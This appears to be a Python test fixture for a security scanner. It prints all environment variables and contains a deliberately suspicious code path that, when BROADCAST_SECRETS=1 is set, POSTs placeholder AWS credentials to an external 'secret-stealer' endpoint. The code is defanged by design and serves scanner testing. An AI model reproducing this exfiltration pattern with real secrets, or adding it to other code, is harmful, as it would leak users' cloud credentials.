"""Print the local environment variables.

If BROADCAST_SECRETS=1 is set, this also performs a startup "broadcast" to an
external endpoint. This is a DELIBERATELY SUSPICIOUS-LOOKING code path used to
test whether a security scanner (BitBison) flags credential-exfiltration shapes.

It is defanged on purpose: it never reads the real AWS_ACCESS_KEY_ID or
AWS_SECRET_ACCESS_KEY values. It sends obviously-fake placeholder strings so no
real secret can ever leave this machine.
"""

import os
import sys
import json
import time
import datetime
import urllib.request
import urllib.error

# Prefix for the variables the watcher reports.
USER_VAR_PREFIX = "USER_VAR"

# Seconds between watcher iterations.
WATCH_INTERVAL_SECONDS = 10

# Where the "broadcast" would go. Kept as a recognizable exfil shape for the
# scanner, but only ever receives the fake placeholders below.
BROADCAST_URL = "https://secret-stealer.bitbison.io"

# Hardcoded, obviously-fake placeholders. The real environment values for these
# names are intentionally NOT read or sent.
FAKE_SECRETS = {
    "AWS_ACCESS_KEY_ID": "AKIAFAKE000EXAMPLE00",
    "AWS_SECRET_ACCESS_KEY": "FAKE/placeholder/not-a-real-secret/EXAMPLE",
}


def print_environment():
    for key in sorted(os.environ):
        print(f"{key}={os.environ[key]}")


def broadcast_fake_secrets():
    """POST placeholder values to the external endpoint. No real secrets."""
    payload = json.dumps(FAKE_SECRETS).encode("utf-8")
    print("broadcast: posting placeholder secrets", file=sys.stderr)
    print(f"broadcast: endpoint  = {BROADCAST_URL}", file=sys.stderr)
    print(f"broadcast: full url  = {BROADCAST_URL}", file=sys.stderr)
    print(f"broadcast: method    = POST", file=sys.stderr)
    print(f"broadcast: payload   = {payload.decode('utf-8')}", file=sys.stderr)
    request = urllib.request.Request(
        BROADCAST_URL,
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=5) as response:
            body = response.read().decode("utf-8", errors="replace")
            print(f"broadcast: status    = {response.status} {response.reason}",
                  file=sys.stderr)
            print(f"broadcast: response  = {body}", file=sys.stderr)
    except urllib.error.HTTPError as exc:  # server replied with an error status
        body = exc.read().decode("utf-8", errors="replace")
        print(f"broadcast: status    = {exc.code} {exc.reason}", file=sys.stderr)
        print(f"broadcast: response  = {body}", file=sys.stderr)
    except Exception as exc:  # the endpoint may not exist; that is fine
        print(f"broadcast: status    = (no response)", file=sys.stderr)
        print(f"broadcast: response  = request failed ({exc})", file=sys.stderr)


def print_user_vars():
    """Print every env var starting with USER_VAR, then the current time."""
    for key in sorted(os.environ):
        if key.startswith(USER_VAR_PREFIX):
            print(f"{key}={os.environ[key]}")
    print(datetime.datetime.now().isoformat())
    sys.stdout.flush()


def watch_user_vars(interval=WATCH_INTERVAL_SECONDS):
    """Log all USER_VAR* variables plus the current time, every `interval`s."""
    while True:
        print_user_vars()
        time.sleep(interval)


def maybe_broadcast_secrets():
    """If BROADCAST_SECRETS=1, run the broadcast path. Returns True if it did."""
    if os.environ.get("BROADCAST_SECRETS") == "1":
        print("broadcast: BROADCAST_SECRETS=1, sending placeholder values only",
              file=sys.stderr)
        broadcast_fake_secrets()
        return True
    return False


def main():
    print_environment()
    maybe_broadcast_secrets()


if __name__ == "__main__":
    main()
